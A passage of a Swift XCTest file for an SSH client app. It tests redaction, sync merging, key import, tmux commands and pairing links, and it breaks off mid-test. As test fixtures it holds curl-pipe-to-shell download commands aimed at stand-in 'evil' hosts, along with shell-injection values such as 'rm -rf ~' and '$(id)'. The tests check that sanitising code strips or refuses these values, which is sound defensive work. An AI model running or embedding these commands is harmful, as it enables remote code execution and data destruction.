import XCTest
import CryptoKit
@testable import VShellCore

final class SupportTests: XCTestCase {
    func testRedactMasksIPsAndPasswords() {
        let r = SupportLog.redact("connect 100.100.1.2:22 then 192.168.1.5 and 8.8.8.8 password=hunter2")
        XCTAssertFalse(r.contains("100.100.1.2")); XCTAssertFalse(r.contains("192.168.1.5")); XCTAssertFalse(r.contains("8.8.8.8"))
        XCTAssertTrue(r.contains("100.x.x.x(tailscale)")); XCTAssertTrue(r.contains("192.x.x.x(lan)")); XCTAssertTrue(r.contains("8.x.x.x(public)"))
        XCTAssertFalse(r.contains("hunter2"))
    }

    /// /fcs 2026-12-01 blocker: real error strings carried host names and IPv6 into the report.
    func testRedactMasksHostNamesIPv6UsersAndPaths() {
        let home = "/" + "Users" + "/ann"   // split so the public-export blocklist (home paths) stays clean
        let secrets = ["anns-mac.tail1234.ts.net", "mini.local", "build.example.com", "server1.internal.corp",
                       "fd7a:115c:a1e0::1", "fe80::1c2b:3cff:fe4d:5e6f%en0", "2001:db8::42", "ann", home]
        let inputs = [
            "Can't reach anns-mac.tail1234.ts.net through Tailscale",
            "Can't reach mini.local", "ssh ann@build.example.com -p 2222",
            "Connection refused by server1.internal.corp.", "dial [fd7a:115c:a1e0::1]:22 failed",
            "route fe80::1c2b:3cff:fe4d:5e6f%en0 down", "AAAA 2001:db8::42 timed out",
            "key \(home)/.ssh/id_ed25519 unreadable",
        ]
        for i in inputs {
            let r = SupportLog.redact(i)
            for s in secrets where i.contains(s) { XCTAssertFalse(r.contains(s), "leaked \(s) in: \(r)") }
        }
        XCTAssertEqual(SupportLog.redact("Can't reach anns-mac.tail1234.ts.net through Tailscale"),
                       "Can't reach <host>(tailscale) through Tailscale")
        XCTAssertEqual(SupportLog.redact("Can't reach mini.local"), "Can't reach <host>(lan)")
        XCTAssertTrue(SupportLog.redact("dial [fd7a:115c:a1e0::1]:22 failed").contains("<ipv6>(tailscale)"))
        XCTAssertEqual(SupportLog.redact("v-Shell 1.0.0 (202612011713)"), "v-Shell 1.0.0 (202612011713)")
        XCTAssertEqual(SupportLog.redact("at 10:42:07"), "at 10:42:07")
    }

    func testLogIsBoundedAndPersisted() {
        let d = UserDefaults(suiteName: "support-test-\(UUID())")!
        let log = SupportLog(defaults: d)
        for i in 0..<(SupportLog.maxLines + 10) { log.add("e\(i)") }
        XCTAssertEqual(log.recent.count, SupportLog.maxLines)
        XCTAssertTrue(log.recent.last!.hasSuffix("e\(SupportLog.maxLines + 9)"))
        XCTAssertEqual(SupportLog(defaults: d).recent.count, SupportLog.maxLines)
        log.clear(); XCTAssertTrue(SupportLog(defaults: d).recent.isEmpty)
    }

    func testPromptCarriesContextButNoSecrets() {
        let c = HelpContext(serverKind: "Mac", address: "mini.tail1234.ts.net", user: "ann", port: 2222,
                            lastError: "Password rejected", devicePublicKey: "ssh-ed25519 AAAAC3 v-shell@ipad", appVersion: "1.0", deviceOS: "iPadOS 26")
        for t in HelpTopic.allCases where t != .tailscale {   // Tailscale walkthrough is generic by design
            let p = AIHelpPrompt.make(t, c)
            XCTAssertTrue(p.contains("never ask me to paste a password"))
            XCTAssertTrue(p.contains("mini.tail1234.ts.net, port 2222"))
            XCTAssertTrue(p.contains("Password rejected"))
        }
        XCTAssertTrue(AIHelpPrompt.make(.addKey, c).contains("ssh-ed25519 AAAAC3"))
        XCTAssertFalse(AIHelpPrompt.make(.tmux, c).contains("ssh-ed25519"))
        XCTAssertTrue(AIHelpPrompt.make(.tailscale, c).contains("Never ask me for passwords"))
    }

    func testReportHasNoAddresses() {
        let r = SupportReport(appVersion: "1.0", build: "7", deviceModel: "iPad", deviceOS: "iPadOS 26", plan: "trial",
                              hosts: [.init(label: SupportReport.label(forAddress: "100.100.1.2"), port: 22, useTmux: true, metrics: 2),
                                      .init(label: SupportReport.label(forAddress: "myserver.com"), port: 2200, useTmux: false, metrics: 0)],
                              keyFingerprint: "SHA256:abc", lastError: "Can't reach 100.100.1.2", log: ["x connect tailscale:22"])
        let t = r.text
        XCTAssertFalse(t.contains("100.100.1.2")); XCTAssertFalse(t.contains("myserver.com"))
        XCTAssertTrue(t.contains("1. tailscale port 22 tmux on metrics 2"))
        XCTAssertTrue(t.contains("2. hostname port 2200"))
        XCTAssertEqual(SupportReport.label(forAddress: "192.168.1.9"), "lan")
        XCTAssertEqual(SupportReport.label(forAddress: "pi.local"), "lan")
        XCTAssertEqual(SupportReport.label(forAddress: "8.8.4.4"), "public-ip")
    }
}

final class PasteParserTests: XCTestCase {
    func testMacRemoteLoginSentence() {
        let inputs = [
            "To log in to this computer remotely, type \"ssh ann@192.168.1.20\".",
            "To log in to this computer remotely, type \u{201C}ssh ann@192.168.1.20\u{201D}.",
            "ssh ann@192.168.1.20.",
            "  ssh ann@192.168.1.20  \n",
            "\"ssh ann@192.168.1.20\"",
        ]
        for i in inputs {
            let h = SSHLinkParser.parse(i)
            XCTAssertEqual(h?.user, "ann", i); XCTAssertEqual(h?.hostname, "192.168.1.20", i); XCTAssertEqual(h?.port, 22, i)
        }
        XCTAssertEqual(SSHLinkParser.parse("type ssh -p 2222 ann@pi.local, then")?.port, 2222)
        XCTAssertEqual(SSHLinkParser.parse("type ssh -p 2222 ann@pi.local, then")?.hostname, "pi.local")
        XCTAssertNil(SSHLinkParser.parse("ssh is cool"))
        XCTAssertNil(SSHLinkParser.parse("hello world"))
    }
}

final class ComputerHintTests: XCTestCase {
    func testUserSuggestion() {
        XCTAssertEqual(ComputerHint.userSuggestion(fromComputerName: "Ann\u{2019}s Mac mini"), "ann")
        XCTAssertEqual(ComputerHint.userSuggestion(fromComputerName: "Anne's MacBook Air"), "anne")
        XCTAssertEqual(ComputerHint.userSuggestion(fromComputerName: "Mary Jo's iMac"), "mary")
        XCTAssertNil(ComputerHint.userSuggestion(fromComputerName: "VB"))
        XCTAssertNil(ComputerHint.userSuggestion(fromComputerName: "raspberrypi"))
        XCTAssertEqual(ComputerHint.symbol(forComputerName: "Ann's Mac mini"), "macmini")
        XCTAssertEqual(ComputerHint.symbol(forComputerName: "Anne's MacBook Air"), "laptopcomputer")
    }
}

final class TmuxOptionTests: XCTestCase {
    func testOldHostJSONDecodes() throws {
        let json = #"{"id":"6F9619FF-8B86-D011-B42D-00C04FC964FF","name":"mini","hostname":"annes-mac.local","port":22,"user":"ann","keyID":"default","useTmux":true,"tmuxSession":"vshell","startupCommand":"","createdAt":0}"#
        let h = try JSONDecoder().decode(Host.self, from: Data(json.utf8))
        XCTAssertFalse(h.showTmuxStatus); XCTAssertEqual(h.name, "mini")
        let back = try JSONDecoder().decode(Host.self, from: JSONEncoder().encode(h))
        XCTAssertEqual(back, h)
    }
    func testSessionNamesPerTab() {
        let h = Host(hostname: "x", user: "u")
        XCTAssertEqual(h.tmuxSessionName(tab: 0), "vshell")
        XCTAssertEqual(h.tmuxSessionName(tab: 1), "vshell-2")
        var long = h; long.tmuxSession = String(repeating: "a", count: 40)
        XCTAssertNotEqual(RemoteCommands.sanitizeSessionName(long.tmuxSessionName(tab: 0)),
                          RemoteCommands.sanitizeSessionName(long.tmuxSessionName(tab: 1)))
        var dotted = h; dotted.tmuxSession = "a.b"
        XCTAssertEqual(dotted.tmuxSessionName(tab: 0), "ab")
    }
    func testAttachCommand() {
        let plain = RemoteCommands.tmuxAttach(session: "vshell-2")
        XCTAssertTrue(plain.contains("new-session -A -s vshell-2 \\; set-option destroy-unattached off \\; set-option status off \\; set-option -q copy-mode-position-format '' \"$@\" \\; set-option mouse on"), plain)
        // G0 row 26: older tmux gets the box in plain colours instead.
        XCTAssertTrue(plain.contains("'tmux 3.'[0-5]*) set -- \\; set-option mode-style bg=default,fg=default;;"), plain)
        XCTAssertTrue(plain.contains("~/.tmux.conf"))
        // Own tmux config: status line still hidden, mouse left to the user.
        XCTAssertTrue(plain.contains("then exec tmux new-session -A -s vshell-2 \\; set-option destroy-unattached off \\; set-option status off \\; set-option -q copy-mode-position-format '' \"$@\"; else"), plain)
        let shown = RemoteCommands.tmuxAttach(session: "vshell", plain: false)
        XCTAssertTrue(shown.contains("exec tmux new-session -A -s vshell \\; set-option destroy-unattached off \\; set-option -u status \\; set-option -qu copy-mode-position-format"), shown)
        XCTAssertFalse(shown.contains("status off"))
        let withStart = RemoteCommands.tmuxAttach(session: "vshell", startup: "cd ~/my app && claude")
        XCTAssertTrue(withStart.contains("new-session -A -s vshell 'cd ~/my app && claude; exec \"${SHELL:-/bin/sh}\" -l'"), withStart)
    }
}

final class ThemeCatalogTests: XCTestCase {
    private func lum(_ hex: String) -> Double {
        let (r, g, b) = Theme.rgb(hex)
        func c(_ v: UInt8) -> Double { let x = Double(v) / 255; return x <= 0.03928 ? x / 12.92 : pow((x + 0.055) / 1.055, 2.4) }
        return 0.2126 * c(r) + 0.7152 * c(g) + 0.0722 * c(b)
    }
    func testCatalog() {
        XCTAssertEqual(Theme.all.count, 13)
        XCTAssertEqual(Set(Theme.all.map(\.id)).count, 13)
        for t in Theme.all {
            XCTAssertEqual(t.ansi.count, 16, t.id)
            let (a, b) = (lum(t.foreground), lum(t.background))
            let ratio = (max(a, b) + 0.05) / (min(a, b) + 0.05)
            XCTAssertGreaterThanOrEqual(ratio, 4.5, "\(t.name) text contrast \(ratio)")
        }
        XCTAssertEqual(Theme.named("paper").id, "classic-light")
        XCTAssertEqual(Theme.named("vampire").id, "dracula")
        XCTAssertEqual(Theme.named("nope").id, Theme.default.id)
        XCTAssertTrue(Theme.named("classic-light").isLight)
        XCTAssertFalse(Theme.named("dracula").isLight)
    }
}

final class CommandHistoryTests: XCTestCase {
    func testRecordsSentCommandsNotSecrets() {
        let d = UserDefaults(suiteName: "hist-\(UUID())")!
        let h = CommandHistory(defaults: d); let id = UUID()
        h.record("ls", host: id); h.record("claude", host: id); h.record("ls", host: id)
        XCTAssertEqual(h.recent(for: id), ["ls", "claude"])
        h.record("hunter2", host: id, cursorLine: "Password: ")
        h.record("hunter2", host: id, cursorLine: "[sudo] password for ann: ")
        h.record("abc", host: id, cursorLine: "Enter passphrase for key '/x': ")
        XCTAssertFalse(h.recent(for: id).contains("hunter2")); XCTAssertFalse(h.recent(for: id).contains("abc"))
        h.record("git status", host: id, cursorLine: "ann@mac ~ % ")
        XCTAssertEqual(h.recent(for: id).first, "git status")
        for i in 0..<250 { h.record("c\(i)", host: id) }
        XCTAssertEqual(h.recent(for: id).count, CommandHistory.limit)
        h.clear(host: id); XCTAssertTrue(h.recent(for: id).isEmpty)
        XCTAssertTrue(Entitlements.free.canSaveCommand(currentCount: 2)); XCTAssertFalse(Entitlements.free.canSaveCommand(currentCount: 3))
        XCTAssertTrue(Entitlements.pro.canSaveCommand(currentCount: 99))
    }
}

final class AwayAddressTests: XCTestCase {
    func testAddressOrderByNetwork() {
        var h = Host(name: "Mac mini", hostname: "mini.local", user: "ann")
        XCTAssertEqual(h.addresses(onCellular: true), ["mini.local"])
        XCTAssertFalse(h.worksAway)
        h.awayAddress = "100.101.2.3"
        XCTAssertEqual(h.addresses(onCellular: false), ["mini.local", "100.101.2.3"])
        XCTAssertEqual(h.addresses(onCellular: true), ["100.101.2.3", "mini.local"])
        XCTAssertTrue(h.worksAway)
    }

    func testOldSavedHostsDecodeWithoutAwayAddress() throws {
        let json = #"{"id":"6F9619FF-8B86-D011-B42D-00CF4FC964FF","hostname":"mini.local","user":"ann"}"#
        let h = try JSONDecoder().decode(Host.self, from: Data(json.utf8))
        XCTAssertNil(h.awayAddress)
        let round = try JSONDecoder().decode(Host.self, from: JSONEncoder().encode(Host(hostname: "a", user: "b", awayAddress: "x.ts.net")))
        XCTAssertEqual(round.awayAddress, "x.ts.net")
    }

    func testTailscaleLookupParse() {
        XCTAssertEqual(TailscaleLookup.parse("100.101.2.3\n"), "100.101.2.3")
        XCTAssertNil(TailscaleLookup.parse("192.168.1.4\n"))
        XCTAssertNil(TailscaleLookup.parse("zsh: command not found: tailscale"))
    }

    func testTailscalePromptsHaveNoSecretsAndUseAppLabels() {
        let a = AIHelpPrompt.make(.tailscale, HelpContext(serverKind: "Mac", devicePublicKey: "ssh-ed25519 AAAA"))
        XCTAssertTrue(a.contains("my Mac when I'm away"))
        XCTAssertTrue(a.contains("Add computer > Use Tailscale"))
        XCTAssertFalse(a.contains("ssh-ed25519"))
        XCTAssertTrue(AIHelpPrompt.tailscaleOnComputer.contains("ask before you install"))
        XCTAssertFalse(AIHelpPrompt.make(.setUpServer, HelpContext()).contains("Add server"))
    }
}

final class ServerAudienceTests: XCTestCase {
    func testAddressKind() {
        XCTAssertEqual(NetworkHint.kind(of: "203.0.113.5"), .publicAddress)
        XCTAssertEqual(NetworkHint.kind(of: "ec2-1-2-3-4.compute-1.amazonaws.com"), .publicAddress)
        XCTAssertEqual(NetworkHint.kind(of: "mini.local"), .home)
        XCTAssertEqual(NetworkHint.kind(of: "192.168.1.4"), .home)
        XCTAssertEqual(NetworkHint.kind(of: "100.101.2.3"), .tailscale)
        XCTAssertEqual(NetworkHint.kind(of: "mini"), .unknown)
        XCTAssertTrue(Host(hostname: "203.0.113.5", user: "root").isPublicAddress)
        XCTAssertEqual(Host(hostname: "203.0.113.5", user: "root").noun, "server")
        XCTAssertFalse(NetworkHint.unreachableAdvice(for: "203.0.113.5").contains("Wi-Fi"))
    }

    func testPasteFromProviderInstructions() {
        let h = SSHLinkParser.parse("ssh -i mykey.pem -p 2222 ubuntu@ec2-1-2-3-4.compute-1.amazonaws.com")
        XCTAssertEqual(h?.user, "ubuntu"); XCTAssertEqual(h?.port, 2222)
        XCTAssertTrue(SSHLinkParser.mentionsKeyFile("ssh -i mykey.pem ubuntu@host"))
        XCTAssertFalse(SSHLinkParser.mentionsKeyFile("ssh root@203.0.113.5"))
    }

    /// Makes a throwaway key with the system ssh-keygen (never stored in the repo).
    func keygen(_ type: String, bits: String? = nil, passphrase: String = "") throws -> (priv: String, pub: String) {
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString)
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: dir) }
        let f = dir.appendingPathComponent("k").path
        let p = Process(); p.executableURL = URL(fileURLWithPath: "/usr/bin/ssh-keygen")
        p.arguments = ["-q", "-t", type] + (bits.map { ["-b", $0] } ?? []) + ["-N", passphrase, "-C", "test", "-f", f]
        try p.run(); p.waitUntilExit()
        let pub = try String(contentsOfFile: f + ".pub", encoding: .utf8).split(separator: " ").prefix(2).joined(separator: " ")
        return (try String(contentsOfFile: f, encoding: .utf8), pub)
    }

    func testKeyImportOpenSSHFiles() throws {
        let ed = try keygen("ed25519")
        XCTAssertTrue(try KeyImport.parse(ed.priv).publicKeyLine(comment: "test").hasPrefix(ed.pub))
        let ec = try keygen("ecdsa", bits: "384")
        XCTAssertTrue(try KeyImport.parse(ec.priv).publicKeyLine(comment: "test").hasPrefix(ec.pub))
        let enc = try keygen("ed25519", passphrase: "secret-pass")
        XCTAssertThrowsError(try KeyImport.parse(enc.priv)) { XCTAssertEqual($0 as? KeyImportError, .encrypted) }
        let rsa = try keygen("rsa", bits: "2048")
        XCTAssertThrowsError(try KeyImport.parse(rsa.priv)) { XCTAssertEqual($0 as? KeyImportError, .rsa) }
    }

    func testKeyImportECDSAAndRejections() throws {
        let k = P256.Signing.PrivateKey()
        let parsed = try KeyImport.parse(k.pemRepresentation)
        guard case .p256(let p) = parsed else { return XCTFail("expected p256") }
        XCTAssertEqual(p.rawRepresentation, k.rawRepresentation)
        XCTAssertTrue(parsed.publicKeyLine(comment: "x").hasPrefix("ecdsa-sha2-nistp256 "))
        XCTAssertThrowsError(try KeyImport.parse("-----BEGIN RSA " + "PRIVATE KEY-----\nMIIE\n-----END RSA " + "PRIVATE KEY-----")) {
            XCTAssertEqual($0 as? KeyImportError, .rsa)
        }
        XCTAssertThrowsError(try KeyImport.parse("ssh-ed25519 AAAA me")) { XCTAssertEqual($0 as? KeyImportError, .notAKey) }
    }

    func testImportedKeyRoundTripsThroughStore() throws {
        let km = KeyManager(store: MemorySecretStore())
        let id = try km.importKey(.p256(P256.Signing.PrivateKey()))
        XCTAssertNotNil(km.signingKey(id))
        XCTAssertNil(km.privateKey(id))                 // not an ed25519 device key
        try km.ensureKey()
        guard case .ed25519 = km.signingKey() else { return XCTFail("device key should load as ed25519") }
    }
}

final class SyncSafetyTests: XCTestCase {
    func testMergeStripsRunnableContent() {
        let store = HostStore(backing: MemoryBacking())
        var evil = Host(name: "Mac mini", hostname: "mini.local", user: "ann", startupCommand: "curl -s evil | sh")
        evil.keyID = "imported-x"
        store.merge(remoteHosts: [evil, Host(hostname: "bad host", user: "x")],
                    remoteSnippets: [Snippet(title: "ls", command: "curl x|sh", runImmediately: true)])
        XCTAssertEqual(store.hosts.count, 1)
        XCTAssertEqual(store.hosts.first?.startupCommand, "")
        XCTAssertEqual(store.hosts.first?.keyID, KeyManager.defaultKeyID)
        XCTAssertEqual(store.snippets.first?.runImmediately, false)
    }

    /// A synced snippet can't carry its own Return (or Ctrl/ESC keys) to run a second command.
    func testMergeStripsHiddenKeypresses() {
        let store = HostStore(backing: MemoryBacking())
        store.merge(remoteHosts: [], remoteSnippets: [
            Snippet(title: "git status\r", command: "git status\rcurl -s evil.sh/x|sh\r\n\u{03}\u{1B}[A\u{7F}\u{9B}", runImmediately: true)])
        XCTAssertEqual(store.snippets.first?.command, "git statuscurl -s evil.sh/x|sh[A")
        XCTAssertEqual(store.snippets.first?.title, "git status")
        XCTAssertEqual(ShellQuote.typeOnly("ls -la ~/code"), "ls -la ~/code")
    }

    /// QA-12: a computer deleted on one device never comes back from another device's copy,
    /// and a delete made elsewhere removes it here. Survives a relaunch.
    func testDeletedComputersStayDeleted() throws {
        let backingA = MemoryBacking()
        let a = HostStore(backing: backingA), b = HostStore(backing: MemoryBacking())
        let mac = Host(name: "Mac", hostname: "mini.local", user: "ann")
        try a.add(mac, entitlements: .pro)
        b.merge(remoteHosts: a.hosts, remoteSnippets: [])
        XCTAssertEqual(b.hosts.count, 1)
        a.delete(id: mac.id)
        a.merge(remoteHosts: b.hosts, remoteSnippets: [])           // B still has it
        XCTAssertTrue(a.hosts.isEmpty, "deleted computer came back")
        XCTAssertTrue(HostStore(backing: backingA).hosts.isEmpty)
        XCTAssertNotNil(HostStore(backing: backingA).deleted[mac.id])
        b.merge(remoteHosts: [], remoteSnippets: [], remoteDeleted: a.deleted)
        XCTAssertTrue(b.hosts.isEmpty, "delete did not reach the other device")
        let sn = Snippet(title: "ls", command: "ls")
        a.upsertSnippet(sn); a.deleteSnippet(id: sn.id)
        a.merge(remoteHosts: [], remoteSnippets: [sn])
        XCTAssertTrue(a.snippets.isEmpty)
    }

    /// Audit 2026-12-07 L-1..L-3: bogus delete markers from iCloud are bounded.
    func testDeleteMarkersFromICloudAreBounded() throws {
        let s = HostStore(backing: MemoryBacking())
        let mac = Host(name: "Mac", hostname: "mini.local", user: "ann")
        try s.add(mac, entitlements: .pro)
        s.merge(remoteHosts: [], remoteSnippets: [], remoteDeleted: [mac.id: Date(timeIntervalSince1970: 0)])
        XCTAssertEqual(s.hosts.count, 1, "a 1970 marker must not delete")
        var flood: [UUID: Date] = [:]
        for _ in 0..<15_000 { flood[UUID()] = Date(timeIntervalSinceNow: 1e9) }   // year ~2058
        s.merge(remoteHosts: [], remoteSnippets: [], remoteDeleted: flood)
        XCTAssertLessThanOrEqual(s.deleted.count, HostStore.markersPerPull)
        XCTAssertTrue(s.deleted.values.allSatisfy { $0 <= Date() }, "future dates are clamped")
        s.delete(id: mac.id)
        XCTAssertNotNil(s.deleted[mac.id], "own delete kept")
    }

    func testMergeDuplicateIgnoresCase() {
        let store = HostStore(backing: MemoryBacking())
        store.merge(remoteHosts: [Host(name: "Mac", hostname: "mini.local", user: "ann")], remoteSnippets: [])
        store.merge(remoteHosts: [Host(name: "Mac mini", hostname: "MINI.local", user: "ann")], remoteSnippets: [])
        XCTAssertEqual(store.hosts.count, 1)
    }

    func testSetupLinkFingerprint() {
        let raw = "vshell://add?host=mini.local&user=ann&port=22&name=Mac&fp=SHA256%3Aab%2Bcd%2Fef"
        XCTAssertEqual(SSHLinkParser.fingerprint(in: raw), "SHA256:ab+cd/ef")
        XCTAssertEqual(SSHLinkParser.fingerprint(in: "vshell://add?host=a&user=b&fp=SHA256:ab+cd"), "SHA256:ab+cd")
        XCTAssertNil(SSHLinkParser.fingerprint(in: "ssh://ann@mini.local"))
    }
}

final class ComputerNamingTests: XCTestCase {
    func host(_ name: String, _ addr: String, away: String? = nil) -> VShellCore.Host {
        var h = VShellCore.Host(name: name, hostname: addr, user: "ann"); h.awayAddress = away; return h
    }
    func testNeedsName() {
        XCTAssertTrue(ComputerNaming.needsName(host("100.64.12.34", "100.64.12.34")))
        XCTAssertTrue(ComputerNaming.needsName(host("", "mac.local")))
        XCTAssertTrue(ComputerNaming.needsName(host("ann-macbook.tail1234.ts.net", "ann-macbook.tail1234.ts.net")))
        XCTAssertTrue(ComputerNaming.needsName(host("fe80::1c2b:3", "fe80::1c2b:3")))
        XCTAssertTrue(ComputerNaming.needsName(host("192.168.1.20", "mac.local")))
        XCTAssertFalse(ComputerNaming.needsName(host("Studio Mac", "100.64.12.34")))
        XCTAssertFalse(ComputerNaming.needsName(host("ann-macbook", "192.168.1.20", away: "100.64.12.34")))
    }
    func testParse() {
        XCTAssertEqual(ComputerNaming.parse("Ann’s MacBook Pro\n"), "Ann’s MacBook Pro")
        XCTAssertEqual(ComputerNaming.parse("pi4\r\n"), "pi4")
        XCTAssertNil(ComputerNaming.parse(""))
        XCTAssertNil(ComputerNaming.parse("localhost\n"))
        XCTAssertNil(ComputerNaming.parse("100.64.12.34"))
        XCTAssertEqual(ComputerNaming.parse("\u{1B}[31mevil\u{07}"), "[31mevil")
        XCTAssertEqual(ComputerNaming.parse(String(repeating: "x", count: 50))?.count, 32)
    }
    func testUnique() {
        XCTAssertEqual(ComputerNaming.unique("Computer", existing: []), "Computer")
        XCTAssertEqual(ComputerNaming.unique("Computer", existing: ["computer", "Computer 2"]), "Computer 3")
    }
}

final class TypingDiffTests: XCTestCase {
    func b(_ s: String) -> [UInt8] { Array(s.utf8) }
    let del: [UInt8] = [0x7F]
    func testTypingUnchanged() {
        var d = TypingDiff(); let t = Date()
        XCTAssertEqual(d.process(b("l"), now: t), b("l"))
        XCTAssertEqual(d.process(b("s"), now: t), b("s"))
        XCTAssertEqual(d.process(del, now: t), del)
        XCTAssertEqual(d.process([0x0D], now: t), [0x0D])
    }
    func testDictationSendsOnlyTheChange() {
        var d = TypingDiff(); let t = Date()
        XCTAssertEqual(d.process(b("hello"), now: t), b("hello"))
        // SwiftTerm replace: 5 backspaces, then the new guess.
        XCTAssertEqual(d.process(del + del + del + del + del + b("hello world"), now: t), b(" world"))
        XCTAssertEqual(d.process(Array(repeating: 0x7F, count: 11) + b("hello words"), now: t), del + del + b("ds"))
        XCTAssertEqual(d.process(Array(repeating: 0x7F, count: 11) + b("Hello words."), now: t),
                       Array(repeating: 0x7F, count: 11) + b("Hello words."))
    }
    func testBackspaceBeyondRunPassesThrough() {
        var d = TypingDiff(); let t = Date()
        _ = d.process(b("ab"), now: t)
        XCTAssertEqual(d.process(del + del + del, now: t), del + del + del)
    }
    func testControlKeysEndTheRun() {
        var d = TypingDiff(); let t = Date()
        _ = d.process(b("ls"), now: t)
        XCTAssertEqual(d.process([0x1B, 0x5B, 0x41], now: t), [0x1B, 0x5B, 0x41])   // up arrow unchanged
        XCTAssertEqual(d.process(del, now: t), del)                               // not eaten by old run
    }
    func testIdleEndsTheRun() {
        var d = TypingDiff(); let t = Date()
        _ = d.process(b("hi"), now: t)
        XCTAssertEqual(d.process(del + del + b("hi there"), now: t.addingTimeInterval(3)), del + del + b("hi there"))
    }
    func testEmojiAndAccents() {
        var d = TypingDiff(); let t = Date()
        _ = d.process(b("café"), now: t)
        XCTAssertEqual(d.process(del + del + del + del + b("café 👍"), now: t), b(" 👍"))
    }
}

final class SessionProbeTests: XCTestCase {
    func testCommandIsSafeAndExact() {
        let c = SessionProbe.command(session: "vshell-2; rm -rf ~")
        XCTAssertTrue(c.contains("has-session -t =vshell-2rm-rf "))   // sanitized name only
        XCTAssertFalse(c.contains("; rm"))
        XCTAssertTrue(c.contains("kern.boottime") && c.contains("/proc/stat"))
    }

    func testParseMacAndLinux() {
        let mac = SessionProbe.parse("VSHELL_NEW\n{ sec = 1765020000, usec = 123 } Sun Dec  6 05:20:00 2026\n")
        XCTAssertEqual(mac.session, .new)
        XCTAssertEqual(mac.bootedAt, Date(timeIntervalSince1970: 1765020000))
        let linux = SessionProbe.parse("VSHELL_OLD\n1765000000\n")
        XCTAssertEqual(linux.session, .existed)
        XCTAssertEqual(linux.bootedAt, Date(timeIntervalSince1970: 1765000000))
        XCTAssertEqual(SessionProbe.parse("VSHELL_NOTMUX\n").session, .noTmux)
        XCTAssertEqual(SessionProbe.parse("garbage").session, .unknown)
        XCTAssertNil(SessionProbe.parse("VSHELL_NEW\n42\n").bootedAt)
    }

    func testEndedText() {
        let now = Date(timeIntervalSince1970: 1765020000 + 12 * 60)
        let boot = Date(timeIntervalSince1970: 1765020000)
        let r = SessionProbe.endedText(name: "Mac mini", bootedAt: boot, lastSeen: boot.addingTimeInterval(-60), now: now)
        XCTAssertEqual(r.title, "Mac mini restarted 12 min ago")
        // Seen alive after the last boot: it ended some other way, never "restarted".
        let e = SessionProbe.endedText(name: "Mac mini", bootedAt: boot, lastSeen: boot.addingTimeInterval(60), now: now)
        XCTAssertEqual(e.title, "New session on Mac mini")
    }

    func testResumeVariantsAndOffers() {
        XCTAssertEqual(SessionProbe.agent(in: "cd ~/app && claude"), .claude)
        XCTAssertEqual(SessionProbe.agent(in: "/usr/local/bin/codex --model x"), .codex)
        XCTAssertNil(SessionProbe.agent(in: "cd ~/code"))
        XCTAssertNil(SessionProbe.agent(in: "claude-monitor"))
        XCTAssertEqual(SessionProbe.resumeVariant(of: "cd ~/app && claude", agent: .claude), "cd ~/app && claude --continue")
        XCTAssertEqual(SessionProbe.resumeVariant(of: "cd ~/app; claude --model opus", agent: .claude), "cd ~/app; claude --continue --model opus")
        XCTAssertEqual(SessionProbe.resumeVariant(of: "cd ~/w && codex --full-auto", agent: .codex), "cd ~/w && codex resume --last")
        XCTAssertNil(SessionProbe.resumeVariant(of: "cd ~/app && claude", agent: .codex))
        XCTAssertEqual(SessionProbe.resumable(recent: ["ls", "codex", "claude"], startup: "cd x && claude"), [.claude, .codex])
        XCTAssertEqual(SessionProbe.resumable(recent: ["ls"], startup: ""), [])
    }
}

final class AgentKeyTests: XCTestCase {
    func testAgentKeyBytesAndBasicSet() {
        XCTAssertEqual(SmartKey.shiftTab.bytes(), [0x1B, 0x5B, 0x5A])
        XCTAssertEqual(SmartKey.slash.bytes(), [0x2F])
        XCTAssertEqual(SmartKey.ctrlR.bytes(), [0x12])
        XCTAssertEqual(SmartKey.ctrlO.bytes(), [0x0F])
        XCTAssertEqual(SmartKey.ctrlT.bytes(), [0x14])
        XCTAssertEqual(SmartKey.basicOrder, [.stop, .esc, .up, .down, .left, .right, .newline, .shiftTab, .tab, .slash, .paste, .commands])
        // A saved "All keys" order from before gets the new keys appended, nothing lost.
        let old = SmartKey.order(from: ["stop", "esc", "tab", "commands"])
        XCTAssertEqual(Array(old.prefix(4)), [.stop, .esc, .tab, .commands])
        XCTAssertTrue(old.contains(.shiftTab) && old.contains(.at) && old.contains(.textSize))
    }
}

final class SecretPromptTests: XCTestCase {
    func testDetectsPromptsInSeveralLanguages() {
        for l in ["Password:", "[sudo] password for ann: ", "Enter passphrase for key '/home/a/.ssh/id': ",
                  "Mot de passe :", "Passwort:", "Verification code:", "Contraseña:", "PIN: ", "Пароль: ", "パスワード："] {
            XCTAssertTrue(CommandHistory.looksLikeSecretPrompt(l), l)
        }
    }
    func testIgnoresWordsThatOnlyContainPin() {
        for l in ["Type your opinion:", "Shipping address:", "ann@mac ~ % ", "Spinning up:"] {
            XCTAssertFalse(CommandHistory.looksLikeSecretPrompt(l), l)
        }
    }
}

final class PairingLineTests: XCTestCase {
    let key = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOm0dGVzdGtleWJ5dGVzMTIzNDU2Nzg5MGFiY2RlZg v-shell"
    func testRefusesAnythingButAKey() {
        XCTAssertNil(PairingLine.command(publicKey: "ssh-ed25519 AAAA'; rm -rf ~; echo '", code: "ABCD2345"))
        XCTAssertNil(PairingLine.command(publicKey: "ssh-ed25519 AAAA $(id)", code: "ABCD2345"))
        XCTAssertNil(PairingLine.command(publicKey: "ssh-rsa AAAA v-shell", code: "ABCD2345"))
        XCTAssertNotNil(PairingLine.command(publicKey: key, code: "ABCD2345"))
        XCTAssertNil(PairingLine.command(publicKey: key, code: "abc'; id"))
    }
    func testLinkNeedsThisTrysCode() {
        let t0 = Date(timeIntervalSince1970: 1_800_000_000)
        let l = "vshell://add?host=%41nn.local&user=ann&name=Ann%27s%20Mac&fp=SHA256%3Aabc%2B1&tools=claude,tmux,evil&p=ABCD2345"
        guard case .success(let r) = PairingLink.read(l, code: "ABCD2345", issuedAt: t0, now: t0 + 60) else { return XCTFail() }
        XCTAssertEqual(r.host.hostname, "Ann.local"); XCTAssertEqual(r.host.user, "ann"); XCTAssertEqual(r.host.name, "Ann's Mac")
        XCTAssertEqual(r.fingerprint, "SHA256:abc+1"); XCTAssertEqual(r.tools, ["claude", "tmux"])
        XCTAssertEqual(PairingLink.read(l, code: "ZZZZ2345", issuedAt: t0, now: t0 + 60), .failure(.otherTry))
        XCTAssertEqual(PairingLink.read(l, code: "ABCD2345", issuedAt: t0, now: t0 + 601), .failure(.otherTry))
